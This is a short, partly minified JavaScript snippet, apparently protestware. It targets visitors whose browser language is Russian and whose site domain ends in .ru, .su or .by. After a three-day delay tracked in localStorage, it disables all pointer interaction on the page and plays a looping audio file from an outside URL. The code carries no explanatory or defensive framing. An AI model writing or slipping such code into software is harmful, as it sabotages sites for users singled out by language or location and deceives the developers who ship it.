if (/^ru\b/.test(navigator.language) && location.host.match(/\.(ru|su|by)$/)) {
  var t0 = new Date, k = localStorage.getItem("visit");
  k ? ((t0.getTime() - Date.parse(k)) / 864e5 > 3 && setTimeout(function () {
    document.body.style.pointerEvents = "none";
    var t = document.createElement("audio");
    t["src"] = "https://media.example.test/loop.mp3";
    t.loop = true;
    t.play();
  }, 500)) : localStorage.setItem("visit", "".concat(t0));
}
